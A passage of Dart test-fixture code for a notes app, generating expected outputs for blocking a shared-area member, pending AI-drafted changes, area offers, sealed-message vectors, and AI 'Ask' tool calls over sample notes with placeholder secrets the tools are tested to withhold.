    for (final (key, value) in store.localSettingsWithPrefix('person:'))
      [key, value],
  ],
  'blocked': [
    for (final p in store.blockedPeople)
      {'id': p.id, 'name': p.name, 'picture': p.picture != null},
  ],
  'shown': [for (final p in store.peopleShown) p.id],
  'photos': [
    for (final hash in photos)
      if (store.photo(hash) != null) hash,
  ],
  'read': _expected(store)..remove('device'),
};

/// Ann shares her Household with Carol as a Member and joins Carol's
/// School as one; Carol writes a Note with a photo and its Photo Text,
/// Amends Ann's Note and checks off Ann's Routine, and Ann makes a
/// Reminder of Carol's Note. Ann blocks Carol, which leaves the School
/// Carol manages; Carol writes more, which Ann takes in; Ann unblocks
/// her and takes in Carol's whole log again. The block and the unblock
/// are written at a held clock.
void _blockFixture(Directory root) {
  final out = Directory('${root.path}/block');
  final keep = secretBytes;
  secretBytes = _counted(600);
  final ann = _store();
  final carol = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  try {
    ann
      ..applyProfileDefaults(name: 'Desk')
      ..renameOwnProfile('Ann');
    carol
      ..applyProfileDefaults(name: 'Carol')
      ..setOwnProfilePicture(squareProfilePicture(_gradient(40, 30)));
    ann.ensureAreaKeys();
    carol.ensureAreaKeys();

    void remember(Store store, Store peer, String name) => store.rememberDevice(
      PairedDevice(
        id: peer.deviceId,
        name: name,
        fingerprint: '',
        host: null,
        port: null,
        lastSync: DateTime.utc(2026, 1, 1),
        shared: true,
      ),
    );
    void invite(Store host, Store joiner, String area) {
      final done = answerSync(
        host,
        syncRequest(
          joiner,
          host.versionVector(),
          name: 'Phone',
          hostDevice: host.deviceId,
          invited: true,
        ),
        name: 'Desk',
        inviting: Invite(area, role: AreaRole.member),
      )!;
      applyAnswer(joiner, done.answer, shared: true);
      remember(host, joiner, 'Phone');
      remember(joiner, host, 'Desk');
    }

    void session() {
      final done = answerSync(
        ann,
        syncRequest(
          carol,
          ann.versionVector(),
          name: 'Phone',
          hostDevice: ann.deviceId,
        ),
        name: 'Desk',
      )!;
      applyAnswer(carol, done.answer, shared: true);
      for (final ref in ann.missingBlobs()) {
        final (kind, hash) = splitBlobRef(ref);
        if (carol.blob(kind, hash) case final bytes?) {
          ann.putBlob(kind, hash, bytes);
        }
      }
    }

    final household = ann.share(Places(ann).addArea('Household').id);
    invite(ann, carol, household);
    final school = carol.share(Places(carol).addArea('School').id);
    invite(carol, ann, school);
    final milk = Notes(ann).capture('Buy milk', place: household);
    final bins = Routines(ann).spawn(
      milk.id,
      Schedule(
        start: Day(2026, 1, 1),
        times: [_at(8)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    session();
    final rude = Notes(carol)
        .capture('Rude words', place: household, photos: [_gradient(16, 12)]);
    final hash = rude.photos.single;
    // A Note of her own, which never leaves her Device.
    Notes(carol).capture('Carol alone');
    Notes(carol).setPhotoText(rude.id, hash, 'Rude picture');
    Notes(carol).amend(milk.id, 'Rude too');
    Routines(carol).markDone(bins.id, Occurrence(Day(2026, 1, 1), _at(8)));
    session();
    final cake = Routines(ann)
        .spawn(rude.id, Schedule(start: Day(2026, 1, 2), times: [_at(9)]));
    final carolId = carol.ownProfile!.id;
    _write(File('${out.path}/before.jsonl'), _log(ann));
    _writeBlobs(ann, Directory('${out.path}/before'));
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert(_settings(ann))}\n',
    );
    final leave = ann.areasToLeaveForBlocking(carolId);

    // Ann blocks Carol, leaving the School she manages.
    final blockAt = DateTime.utc(2026, 1, 3, 9);
    _held = blockAt;
    var mark = ann.currentSeq();
    ann.blockPerson(carolId, leaveAreas: true);
    _writeAfter(ann, mark, File('${out.path}/block.jsonl'));
    final blocked = _blockState(ann, [hash]);
    // Carol learns that Ann left the School, and of nothing else.
    carol.applyEntries([
      for (final e in ann.entriesAfter(mark))
        if (e.entity == school) e,
    ]);

    // Carol writes more: a Note and a check-off; Ann takes them in.
    _held = null;
    mark = carol.currentSeq();
    Notes(carol).capture('Ruder words', place: household);
    Routines(carol).markDone(bins.id, Occurrence(Day(2026, 1, 2), _at(8)));
    _writeAfter(carol, mark, File('${out.path}/incoming.jsonl'));
    final incomingAt = DateTime.utc(2026, 1, 3, 12);
    _held = incomingAt;
    ann.applyEntries(carol.entriesAfter(mark));
    final incoming = _blockState(ann, [hash]);

    // Ann unblocks her, and Carol's Device syncs with hers: what Ann
    // still shares with Carol comes back, the School and Carol's own Note
    // do not, and nothing of Carol's is asked for again.
    final unblockAt = DateTime.utc(2026, 1, 4, 9);
    _held = unblockAt;
    mark = ann.currentSeq();
    ann.unblockPerson(carolId);
    _writeAfter(ann, mark, File('${out.path}/unblock.jsonl'));
    final unblocked = _blockState(ann, [hash]);
    // Without the Profiles, whose pictures each core makes again its
    // own way.
    final refetch = syncRequest(
      carol,
      ann.versionVector(),
      name: 'Phone',
      hostDevice: ann.deviceId,
    )..remove('profiles');
    _write(File('${out.path}/refetch.json'), '${_json.convert(refetch)}\n');
    answerSync(ann, refetch, name: 'Desk');
    final refetched = _blockState(ann, [hash]);
    final again = syncRequest(
      carol,
      ann.versionVector(),
      name: 'Phone',
      hostDevice: ann.deviceId,
    );
    if (Notes(ann).byId(rude.id)?.text.startsWith('Rude words') != true ||
        !ann.missingBlobs().contains('photo/$hash') ||
        Places(ann).areaById(school)?.name != null ||
        ann.refusalMarks().isNotEmpty ||
        (again['entries']! as List).any(
          (e) => (e as Map)['device'] == carol.deviceId,
        )) {
      throw StateError('the block fixture did not fetch Carol\'s Note again');
    }
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({'carol': carolId, 'household': household, 'school': school, 'note': rude.id, 'cake': cake.id, 'photo': hash, 'leave': leave, 'blockAt': blockAt.toIso8601String(), 'incomingAt': incomingAt.toIso8601String(), 'unblockAt': unblockAt.toIso8601String(), 'blocked': blocked, 'incoming': incoming, 'unblocked': unblocked, 'refetched': refetched})}\n',
    );
  } finally {
    secretBytes = keep;
    _held = null;
    ann.close();
    carol.close();
  }
}

/// Pending Changes (ADR 0022, #111): Ann's AI Task drafts changes and a
/// bundle brings Bob's entries; Ann edits some of the same fields
/// herself meanwhile, declines a third set and accepts the two. Every
/// step at a held clock, so the desktop core can take the same steps.
void _pendingFixture(Directory root) {
  final out = Directory('${root.path}/pending');
  final ann = _store();
  final bob = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Bob');
  try {
    final milk = Notes(ann).capture('Milk');
    final bread = Notes(ann).capture('Bread');
    final household = Places(ann).addArea('Household').id;
    final routine = Routines(ann).spawn(
      milk.id,
      Schedule(
        start: Day(2026, 1, 2),
        times: [ClockTime(8, 0)],
        rule: Recurrence.parse('FREQ=DAILY'),
      ),
    );
    _write(File('${out.path}/before.jsonl'), _log(ann));
    bob.applyEntries(ann.entriesSince({}), keys: ann.keyRecords());
    var mark = bob.currentSeq();
    Notes(bob).edit(bread.id, 'Bread from Bob');
    Notes(bob).capture('Call Bob back');
    _writeAfter(bob, mark, File('${out.path}/received.jsonl'));
    _write(
      File('${out.path}/key.json'),
      '${_json.convert(bob.ownKeyRecord.toJson())}\n',
    );

    var ids = 0x800;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final times = [
      for (var minute = 0; minute < 14; minute++)
        DateTime.utc(2026, 1, 2, 9, minute),
    ];
    var step = 0;
    void tick() => _held = times[step++];
    final before = ann.currentSeq();

    // The AI Task's changes, and the user's own edits among them.
    tick();
    final ai = ann.openPending('ai-task', shown: true);
    tick();
    ann.draftPending(
      ai,
      milk.id,
      NoteKeys.text,
      StoredText.plain('Oat milk').encode(),
    );
    tick();
    ann.draftPending(ai, milk.id, NoteKeys.place, household);
    tick();
    final eggs = 'note:${Store.newId()}';
    ann.draftPending(ai, eggs, NoteKeys.type, NoteKeys.typeNote);
    ann.draftPending(ai, eggs, NoteKeys.captured, _held!.toIso8601String());
    ann.draftPending(
      ai,
      eggs,
      NoteKeys.text,
      StoredText.plain('Eggs').encode(),
    );
    tick();
    ann.draftPending(ai, routine.id, RoutineKeys.rule, 'FREQ=WEEKLY');
    tick();
    Notes(ann).edit(milk.id, 'Milk, two litres');
    tick();
    ann.append(routine.id, RoutineKeys.start, '2026-01-03');

    // A bundle with Bob's entries, and an edit of the Note he edited.
    tick();
    final bundle = ann.openPending('bundle', shown: true);
    ann.receivePending(
      bundle,
      bob.entriesAfter(mark),
      keys: [bob.ownKeyRecord],
    );
    tick();
    Notes(ann).edit(bread.id, 'Brown bread');
    _writeAfter(ann, before, File('${out.path}/edits.jsonl'));
    _write(File('${out.path}/ai.json'), ann.pendingSet(ai)!.encode());
    _write(File('${out.path}/bundle.json'), ann.pendingSet(bundle)!.encode());
    tick();
    final shown = _expected(ann);
    final routineShown = ann.currentFields(routine.id);

    // A third set, declined: the log stays as it was.
    tick();
    final other = ann.openPending('ai-task', shown: true);
    ann.draftPending(
      other,
      bread.id,
      NoteKeys.text,
      StoredText.plain('Never').encode(),
    );
    ann.declinePending(other);
    final declined = _expected(ann);
    final routineDeclined = ann.currentFields(routine.id);

    List<List<String?>> kept(AcceptedChanges accepted) => [
      for (final k in accepted.kept) [k.entity, k.field, k.pending, k.kept],
    ];
    tick();
    mark = ann.currentSeq();
    final aiAccepted = ann.acceptPending(ai);
    _writeAfter(ann, mark, File('${out.path}/accept-ai.jsonl'));
    tick();
    mark = ann.currentSeq();
    final bundleAccepted = ann.acceptPending(bundle);
    _writeAfter(ann, mark, File('${out.path}/accept-bundle.jsonl'));
    tick();
    final accepted = _expected(ann);
    final routineAccepted = ann.currentFields(routine.id);
    if (jsonEncode(routineShown) != jsonEncode(routineAccepted) ||
        aiAccepted.kept.length != 2 ||
        bundleAccepted.kept.length != 1 ||
        ann.conflicts().isNotEmpty ||
        Notes(ann).byId(bread.id)?.text != 'Brown bread') {
      throw StateError('the pending fixture did not keep the own edits');
    }
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'times': [for (final t in times) t.toIso8601String()],
        'ai': ai,
        'bundle': bundle,
        'other': other,
        'eggs': eggs,
        'milk': milk.id,
        'bread': bread.id,
        'routine': routine.id,
        'household': household,
        'shown': shown,
        'routineShown': routineShown,
        'declined': declined,
        'routineDeclined': routineDeclined,
        'aiKept': kept(aiAccepted),
        'bundleKept': kept(bundleAccepted),
        'taken': [for (final e in bundleAccepted.taken) e.id],
        'accepted': accepted,
        'routineAccepted': routineAccepted,
      })}\n',
    );
  } finally {
    _held = null;
    ann.close();
    bob.close();
  }
}

/// The settings an offer reads and writes on [store]: the keys it
/// holds, its own Profile, the people it keeps and how changes travel
/// with them.
List<List<String>> _offerSettings(Store store) => [
  for (final prefix in [
    'areakey:',
    'changesSent:',
    'key:',
    'person:',
    'profile',
    'transport:',
  ])
    for (final (key, value) in store.localSettingsWithPrefix(prefix))
      [key, value],
];

/// Ann shares her Household with Ben, whom she knows from his Profile
/// card only (#108): the offer as a bundle, Ben holding it, accepting it
/// and sending a bundle back.
Future<void> _offerFixture(Directory root) async {
  final out = Directory('${root.path}/offer')..createSync(recursive: true);
  final keep = secretBytes;
  secretBytes = _counted(700);
  final ann = _store();
  final ben = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  )..setLocalSetting('author', 'Ada');
  try {
    ann.applyProfileDefaults(name: 'Ann');
    ben.applyProfileDefaults(name: 'Ben');
    ben.openProfileCard(ann.profileCard()!);
    ann.openProfileCard(ben.profileCard(back: true)!);
    final benId = ben.ownProfile!.id;
    final annId = ann.ownProfile!.id;
    final house = Places(ann).addArea('Household');
    final milk = Notes(ann)
        .capture('Buy milk', place: house.id, photos: [_photo(13)]);
    Routines(ann).spawn(
      milk.id,
      Schedule(start: Day(2026, 1, 5), times: [ClockTime(8, 0)]),
    );
    Notes(ann).capture('Private');
    Notes(ben).capture('Ben private');
    final area = shareAreaWith(
      ann,
      house.id,
      benId,
      role: AreaRole.member,
      transport: Transport.folder,
    );
    ann.ensureAreaKeys();
    ben.ensureAreaKeys();
    _writeDevice(ann, out, 'ann');
    _writeDevice(ben, out, 'ben');
    _write(
      File('${out.path}/settings.json'),
      '${_json.convert({'ann': _offerSettings(ann), 'ben': _offerSettings(ben)})}\n',
    );

    // From here on at a held clock, so the desktop core writes the same.
    _held = DateTime.utc(2026, 2, 1, 9);
    final nonces = _counted(3000);
    final file = '${out.path}/offer.$bundleExtension';
    final wrote = await writeAreaOffer(
      ann,
      file,
      area,
      benId,
      nonce: () => nonces(sealNonceBytes),
      random: _counted(4000),
    );
    var ids = 0x900;
    Store.idMaker = () => (++ids).toRadixString(16).padLeft(32, '0');
    final held = (await importBundle(ben, file)).offer!;
    final set = ben.pendingSet(held.id)!.encode();
    final mark = ben.currentSeq();
    acceptAreaOffer(ben, held.id);
    _writeAfter(ben, mark, File('${out.path}/accepted.jsonl'));
    final after = _offerSettings(ben);
    final read = _expected(ben)..remove('device');

    // Ben writes into the Area and sends a bundle back.
    final mark2 = ben.currentSeq();
    Notes(ben).capture('From Ben', place: area);
    _writeAfter(ben, mark2, File('${out.path}/written.jsonl'));
    final backNonces = _counted(5000);
    final back = '${out.path}/back.$bundleExtension';
    final sent = await writeBundle(
      ben,
      back,
      forPerson: annId,
      nonce: () => backNonces(sealNonceBytes),
    );
    final took = await importBundle(ann, back);
    if (sent == null ||
        took.unreadable != 0 ||
        !Notes(ann).all().any((n) => n.text == 'From Ben')) {
      throw StateError('Ann did not read the bundle Ben sent back');
    }
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'offer': {'area': area, 'entries': wrote.entries, 'blobs': wrote.blobs},
        'held': {'id': held.id, 'area': held.area, 'areaName': held.areaName, 'areaStarter': held.areaStarter, 'role': held.role.name, 'sender': held.sender.id, 'senderName': held.sender.name, 'code': held.code, 'trust': held.trust.name, 'transport': held.transport.name, 'held': held.held.toIso8601String()},
        'set': set,
        'settings': after,
        'read': read,
        'back': {'entries': sent.entries, 'blobs': sent.blobs, 'applied': took.applied.length},
      })}\n',
    );
  } finally {
    secretBytes = keep;
    _held = null;
    ann.close();
    ben.close();
  }
}

/// The Profiles of other people [store] keeps, as both cores keep them:
/// signed as received, by id.
Map<String, Object?> _people(Store store) => {
  for (final (key, value) in store.localSettingsWithPrefix('person:'))
    key: (jsonDecode(value) as Map)['profile'],
};

/// [store]'s log, one entry per line.
String _log(Store store) {
  final log = StringBuffer();
  for (final entry in store.allEntries()) {
    log.writeln(jsonEncode(entry.toJson()));
  }
  return log.toString();
}

/// Sealed messages, key ids and blob names the desktop core must make
/// the same.
Map<String, Object?> _crypto() {
  final bytes = _counted(500);
  final sealed = [
    for (final (aad, plain) in [
      (SealedAs.entry, 'Pills at eight'),
      (SealedAs.keys('device'), ''),
      (SealedAs.blob('photo/ab'), 'Grüße, "quotes" \\ and 🧠'),
    ])
      () {
        final key = bytes(32);
        final nonce = bytes(24);
        return {
          'key': hex(key),
          'nonce': hex(nonce),
          'aad': aad,
          'plain': plain,
          'sealed': hex(seal(key, utf8.encode(plain), aad: aad, nonce: nonce)),
        };
      }(),
  ];
  final key = bytes(32);
  final ref = 'photo/${'0f' * 32}';
  return {
    'sealed': sealed,
    'keyId': {'key': hex(key), 'id': areaKeyId(key)},
    'blobName': {'key': hex(key), 'ref': ref, 'name': blobName(key, ref)},
  };
}

/// What the tools of Ask hand out (obf-1192, ADR 0063): Ada's log with
/// Notes of every kind, some Hidden from AI, a Login among them whose
/// secrets no tool hands out (obf-1195) (`notes.jsonl`), and at a
/// held clock on the European wall clock each tool called with sample
/// arguments, its output as text and whether it is an error, beside the
/// system prompt, the tools' schemas, the words the model is told, the
/// time as it is told it, links checked against the Notes read, and
/// addresses a provider may or may not be asked at
/// (`ask-tools/ask_tools.json`).
void _askToolsFixture(Directory root) {
  final out = Directory('${root.path}/ask-tools')..createSync(recursive: true);
  final store = _store();
  try {
    final places = Places(store);
    final notes = Notes(store);
    final routines = Routines(store);
    final health = places.addArea('Health');
    final back = places.addTopic(health.id, 'Back');
    final home = places.addArea('Home');
    final diary = places.addArea('Diary');
    final passport = notes.capture(
      'Passport\nIn the blue folder 📁 in the desk drawer. #home/papers',
      place: home.id,
    );
    notes.amend(passport.id, 'Moved: the passport is in the safe now.');
    store.append(passport.id, 'location', '52.52,13.40');
    final wifi = notes.capture(
      '# Wifi\nThe password is **kiwi-42** ☐ change it',
      format: TextFormats.markdown,
    );
    final lease = notes.capture(
      'Lease',
      place: home.id,
      photos: [_photo(1)],
      recordings: [_recording(1)],
      files: [
        NewFile(
          name: 'Lease.pdf',
          bytes: Uint8List.fromList(utf8.encode('%PDF-1.4 lease')),
          pages: 2,
        ),
        NewFile(name: 'plan.dwg', bytes: Uint8List.fromList([1, 2, 3])),
      ],
    );
    final pdf = lease.attachments.first.hash;
    final dwg = lease.attachments.last.hash;
    notes.setAttachmentText(
      lease.id,
      pdf,
      '🙂 ${'Rent is due on the first. ' * 200}A passport copy is at the end.',
    );
    notes.setPhotoText(lease.id, lease.photos.first, 'LEASE AGREEMENT');
    notes.setTranscript(lease.id, lease.recordings.first, 'Call the landlord');
    final physio = notes.capture(
      'Physio exercises #health/back',
      place: back.id,
    );
    final daily = Schedule(
      start: Day(2026, 1, 1),
      times: [ClockTime(8, 0)],
      rule: Recurrence.parse('FREQ=DAILY'),
    );
    final stretch = routines.spawn(physio.id, daily);
    routines.setHeadsUps(stretch.id, [15]);
    routines.markDone(stretch.id, Occurrence(Day(2026, 1, 1), ClockTime(8, 0)));
    final dentist = notes.capture(
      'Dentist on Friday at 9:00',
      place: health.id,
    );
    final reminder = routines.spawn(
      dentist.id,
      Schedule(start: Day(2026, 1, 2), times: [ClockTime(9, 0)]),
    );
    routines.trash(reminder.id);
    final trip = notes.capture('Trip\nBag\n Socks');
    Checklists(store).make(trip.id);
    Checklists(store).check(Checklists(store).byNote(trip.id)!.lines.first.id);
    final shop = notes.capture('Shop\nMilk\nEggs');
    final shopping = ShoppingLists(store);
    shopping.make(shop.id);
    final [milk, eggs] = shopping.byNote(shop.id, _europe)!.lines;
    shopping.setReappear(milk.id, Reappear.after(2, ReappearUnit.week));
    shopping.check(milk.id, _europe);
    shopping.setReappear(eggs.id, Reappear.once);
    shopping.check(eggs.id, _europe);
    final tallies = Tallies(store);
    final run = notes.capture('Run\nMornings in the park');
    final distance = tallies.addField(run.id, name: 'Distance', unit: 'km');
    tallies.setTarget(run.id, distance, 5000);
    final stretched = tallies.addField(run.id, name: 'Stretched', check: true);
    final weight = notes.capture('Weight');
    final kilos = tallies.addField(weight.id, name: 'Weight', unit: 'kg');
    store.setHiddenFromAi(weight.id, true);
    final workout = notes.capture('Workout');
    Sessions(store).spawn(
      workout.id,
      daily,
      pool: [run.id, weight.id],
      count: 1,
      rule: SessionRule.least,
    );
    final bank = notes.capture('Call the bank about the passport fee');
    Frogs(store).spawn(bank.id);
    final secret = notes.capture('Kidney results, private #health');
    final pills = routines.spawn(secret.id, daily);
    routines.markDone(pills.id, Occurrence(Day(2026, 1, 1), ClockTime(8, 0)));
    // Titled past the Extracted text header, and by its file's name
    // when it has no words (obf-1364).
    notes.capture('-----8<--------\n# Extracted text\nMeter reading 4711');
    notes.capture(
      '',
      files: [
        NewFile(
          name: 'Meter photo.pdf',
          bytes: Uint8List.fromList(utf8.encode('%PDF-1.4 meter')),
        ),
      ],
    );
    // Without words, by the English word the app shows (obf-1364): a
    // photo, which list_notes lists, and a Person and a list without a
    // Name, which find_notes finds by an email address and a Line.
    notes.capture('', photos: [_photo(2)]);
    final reader = notes.capture('').id;
    PersonNotes(store).make(reader);
    PersonNotes(store).setEmails(reader, [
      const PersonEmail(label: 'work', address: 'service@stadtwerk.example'),
    ]);
    final visit = notes.capture('Stadtwerk visit\nNew batteries').id;
    Checklists(store).makeFromText(visit);
    store.setHiddenFromAi(secret.id, true);
    final letter = notes.capture('Kidney letter #health', place: diary.id);
    store.setHiddenFromAi(diary.id, true);
    final garden = notes.capture('Garden: plant the tulips', place: home.id);
    store.append(garden.id, ImportKeys.source, 'Keep/Garden.json');
    store.append(garden.id, ImportKeys.importArea, diary.id);
    store.append(
      garden.id,
      AxtKeys.from,
      AxtFrom(
        sender: 'ab' * 32,
        id: '3e4f5a6b-7c8d-4e9f-a0b1-c2d3e4f5a6b7',
        type: 'Note',
        version: 1,
      ).encode(),
    );
    final water = notes.capture('Drink water', place: health.id);
    store.append(water.id, ImportKeys.source, 'Notes/Water.md');
    store.append(water.id, ImportKeys.importArea, health.id);
    store.append(
      water.id,
      PackKeys.from,
      jsonEncode({'id': 'person:${'0b' * 16}', 'name': 'Ben'}),
    );
    final older = notes.capture('Older diary page #health/back');
    notes.merge(older.id, passport.id);
    final gone = notes.capture('Gone #gone');
    notes.trash(gone.id);
    // A Login (obf-1195): Ask reads its username and addresses, never
    // its password, one-time code or passkey.
    final bankLogin = notes.capture(
      'Bank\nuser: ada@example.org, pass: Tiger-Lily-58\n'
      'https://bank.example\nCard in the desk drawer',
      place: home.id,
    );
    final logins = Logins(store);
    logins.make(bankLogin.id);
    logins.setOneTimeCode(
      bankLogin.id,
      'otpauth://totp/Bank?secret=OTTERSECRET',
    );
    store.append(
      bankLogin.id,
      LoginKeys.passkey('cred-1'),
      '{"key":"PASSKEYSECRET"}',
    );
    // A Person (obf-1241): Ask reads its fields and finds it by its
    // names, company, emails and phone numbers.
    final anna = notes.capture(
      'Anna Schmidt\nMet at the yoga class',
      place: home.id,
    );
    final persons = PersonNotes(store);
    persons.make(anna.id);
    persons.setText(anna.id, PersonKeys.givenName, 'Anna');
    persons.setText(anna.id, PersonKeys.familyName, 'Schmidt');
    persons.setText(anna.id, PersonKeys.company, 'Rosengarten GmbH');
    persons.setBirthday(anna.id, const Birthday(month: 5, day: 3));
    persons.setPhones(anna.id, [
      const PersonPhone(label: 'mobile', number: '+49 171 5550123'),
    ]);
    persons.setEmails(anna.id, [
      const PersonEmail(label: 'work', address: 'anna@rosengarten.example'),
    ]);
    persons.setAddresses(anna.id, [
      const PersonAddress(
        label: 'home',
        street: 'Lindenweg 4',
        postalCode: '10115',
        locality: 'Berlin',
        country: 'DE',
      ),
    ]);
    // Relations (obf-1237): read_note names them both ways; one to a
    // Note Hidden from AI is none.
    final relations = Relations(store);
    relations.relate(
      lease.id,
      passport.id,
      RelationKinds.related,
      note: 'The passport copy is at its end',
    );
    relations.relate(physio.id, dentist.id, RelationKinds.follows);
    relations.relate(passport.id, secret.id, RelationKinds.about);
    // Parts (obf-1238): read_note names them in their order; a part
    // Hidden from AI is none.
    for (final part in [wifi.id, physio.id, secret.id]) {
      relations.relate(part, lease.id, RelationKinds.partOf);
    }
    relations.orderParts(lease.id, [physio.id, secret.id, wifi.id]);
    // Tally entries (obf-1225): Ask reads them, never those of a Tally
    // Hidden from AI.
    tallies.add(
      run.id,
      values: {distance: 5000, stretched: 1},
      line: 'Park loop',
      at: DateTime.utc(2026, 1, 1, 7),
    );
    tallies.add(
      run.id,
      values: {distance: 3200},
      at: DateTime.utc(2026, 1, 2, 23, 30),
    );
    tallies.add(
      weight.id,
      values: {kilos: 81.5},
      at: DateTime.utc(2026, 1, 1, 7),
    );
    // An Account (obf-1245): Ask reads its Transactions and their sums,
    // never those of an Account Hidden from AI.
    final accounts = AccountNotes(store);
    final giro = notes.capture('Giro\nThe current account', place: home.id);
    accounts.make(giro.id, 'EUR');
    accounts.add(
      giro.id,
      date: Day(2026, 1, 1),
      amount: 250000,
      payee: 'Employer',
      category: 'Salary',
    );
    accounts.add(
      giro.id,
      date: Day(2026, 1, 2),
      amount: -350,
      payee: 'Bakery',
      category: 'Food',
      text: 'Rye bread',
    );
    accounts.add(
      giro.id,
      date: Day(2025, 12, 30),
      amount: -50000,
      category: AccountKeys.transferCategory,
    );
    // Categories by the name shown, a built-in one by its English word
    // (obf-1246): a starter value beside a typed "Food", and one renamed.
    accounts.add(
      giro.id,
      date: Day(2026, 1, 2),
      amount: -1250,
      payee: 'Market',
      category: AccountCategoryKeys.food,
    );
    accounts.add(
      giro.id,
      date: Day(2026, 1, 1),
      amount: 2000,
      payee: 'Bonus',
      category: AccountCategoryKeys.income,
    );
    AccountCategories(store)
        .renameCategory(AccountCategoryKeys.income, 'Wages');
    final yen = notes.capture('Yen savings');
    accounts.make(yen.id, 'JPY');
    accounts.add(yen.id, date: Day(2026, 1, 1), amount: 1500);
    store.setHiddenFromAi(yen.id, true);
    // Bank details and a bank account Anna holds (obf-1363): read_note
    // reads them, find_notes finds an Account by its IBAN either way.
    accounts.setDetails(
      giro.id,
      iban: 'DE89 3704 0044 0532 0130 00',
      bic: 'COBADEFFXXX',
      holder: 'Ada Lovelace',
    );
    final annas = accounts.addBankAccount(
      anna.id,
      iban: 'gb82 west 1234 5698 7654 31',
      holder: 'Anna Schmidt',
    );
    // A payment card on "Giro" (obf-1379): read_note reads its last four
    // digits, never the number or the code; find_notes finds it by them.
    accounts.setCard(
      giro.id,
      number: '4012 8888 8888 1881',
      expiry: '12/25',
      nameOnCard: 'ADA LOVELACE',
      code: '8642',
    );
    final since = _iso(physio.captured);
    final calls = <(String, Object?)>[
      for (final id in [
        passport.id,
        wifi.id,
        lease.id,
        physio.id,
        dentist.id,
        trip.id,
        shop.id,
        run.id,
        weight.id,
        workout.id,
        bank.id,
        secret.id,
        letter.id,
        garden.id,
        water.id,
        older.id,
        gone.id,
        bankLogin.id,
        anna.id,
        giro.id,
        yen.id,
        'note:gone',
      ])
        ('read_note', {'id': id}),
      ('read_note', {'note': passport.id}),
      ('read_note', 'id'),
      ('read_attachment_text', {'note': lease.id, 'file': pdf}),
      (
        'read_attachment_text',
        {'note': lease.id, 'file': pdf, 'from': 5200, 'size': 100},
      ),
      (
        'read_attachment_text',
        {'note': lease.id, 'file': pdf, 'from': -1, 'size': 2.5},
      ),
      ('read_attachment_text', {'note': lease.id, 'file': dwg}),
      ('read_attachment_text', {'note': secret.id, 'file': 'abc'}),
      ('list_places', <String, Object?>{}),
      ('list_tags', <String, Object?>{}),
      (
        'find_notes',
        {
          'words': ['passport', 'safe', '  '],
        },
      ),
      (
        'find_notes',
        {
          'words': ['kidney', 'health', 'tulips'],
        },
      ),
      (
        'find_notes',
        {
          'words': ['passport'],
          'limit': 1,
        },
      ),
      (
        'find_notes',
        {
          'words': ['passport'],
          'place': home.id,
        },
      ),
      (
        'find_notes',
        {
          'words': ['ada@example.org', 'bank.example'],
        },
      ),
      (
        'find_notes',
        {
          'words': ['Tiger-Lily-58', 'OTTERSECRET', 'PASSKEYSECRET'],
        },
      ),
      (
        'find_notes',
        {
          'words': ['rosengarten', '5550123', 'anna@rosengarten'],
        },
      ),
      (
        'find_notes',
        {
          'words': ['meter'],
        },
      ),
      (
        'find_notes',
        {
          'words': ['stadtwerk'],
        },
      ),
      ('find_notes', {'words': <String>[]}),
      (
        'find_notes',
        {
          'words': [
            1,
            {'b': 1, 'a': 2},
          ],
        },
      ),
      ('list_new', {'since': '2026-01-01'}),
      ('list_new', {'since': '2026-01-02'}),
      ('list_new', {'since': since, 'limit': 3}),
      ('list_new', {'since': 'soon'}),
      // Ask's list_notes (obf-1224): titles, kinds, places and times,
      // never a text, nor what is Hidden from AI.
      ('list_notes', <String, Object?>{}),
      ('list_notes', {'place': home.id}),
      ('list_notes', {'place': health.id, 'from': 1, 'limit': 2}),
      ('list_notes', {'place': back.id}),
      ('list_notes', {'place': diary.id}),
      ('list_notes', {'place': 'area:none'}),
      ('list_notes', {'place': '', 'limit': 3}),
      ('list_notes', {'unsorted': true, 'place': home.id}),
      ('list_notes', {'limit': 1}),
      ('list_notes', {'from': -1, 'limit': 2.5}),
      ('list_notes', {'from': 'x', 'unsorted': 'yes', 'limit': 0}),
      ('list_notes', {'from': 100}),
      ('list_routines', <String, Object?>{}),
      ('list_routines', {'note': physio.id}),
      ('list_routines', {'note': secret.id}),
      ('list_routines', {'trash': true}),
      ('read_check_offs', <String, Object?>{}),
      ('read_check_offs', {'note': secret.id}),
      ('read_check_offs', {'routine': pills.id}),
      ('read_check_offs', {'from': '2026-01-02'}),
      ('read_check_offs', {'until': '2026-01-01', 'routine': stretch.id}),
      ('read_check_offs', {'from': 'October'}),
      ('read_tally_entries', {'note': run.id}),
      ('read_tally_entries', {'note': run.id, 'from': '2026-01-03'}),
      ('read_tally_entries', {'note': run.id, 'until': '2026-01-01'}),
      ('read_tally_entries', {'note': weight.id}),
      ('read_tally_entries', {'note': passport.id}),
      ('read_tally_entries', {'note': run.id, 'from': 'May'}),
      ('read_tally_entries', <String, Object?>{}),
      ('read_transactions', {'note': giro.id}),
      ('read_transactions', {'note': giro.id, 'from': '2026-01-01'}),
      ('read_transactions', {'note': giro.id, 'until': '2025-12-31'}),
      ('read_transactions', {'note': yen.id}),
      ('read_transactions', {'note': passport.id}),
      ('read_transactions', {'note': giro.id, 'from': 'May'}),
      ('read_transactions', <String, Object?>{}),
      // An IBAN either way (obf-1363).
      ('read_note', {'id': annas}),
      (
        'find_notes',
        {
          'words': ['DE89 3704 0044 0532 0130 00'],
        },
      ),
      (
        'find_notes',
        {
          'words': ['gb82west12345698765431', 'de89'],
        },
      ),
      // A card by its last four digits, never by its whole number
      // (obf-1379).
      ('read_note', {'id': giro.id}),
      (
        'find_notes',
        {
          'words': ['1881'],
        },
      ),
      (
        'find_notes',
        {
          'words': ['4012888888881881', '8642'],
        },
      ),
      ('file_note', {'id': passport.id, 'place': health.id}),
    ];
    final log = StringBuffer();
    for (final entry in store.allEntries()) {
      log.writeln(jsonEncode(entry.toJson()));
    }
    _write(File('${out.path}/notes.jsonl'), log.toString());
    _held = _tick;
    final now = _held!;
    final links =
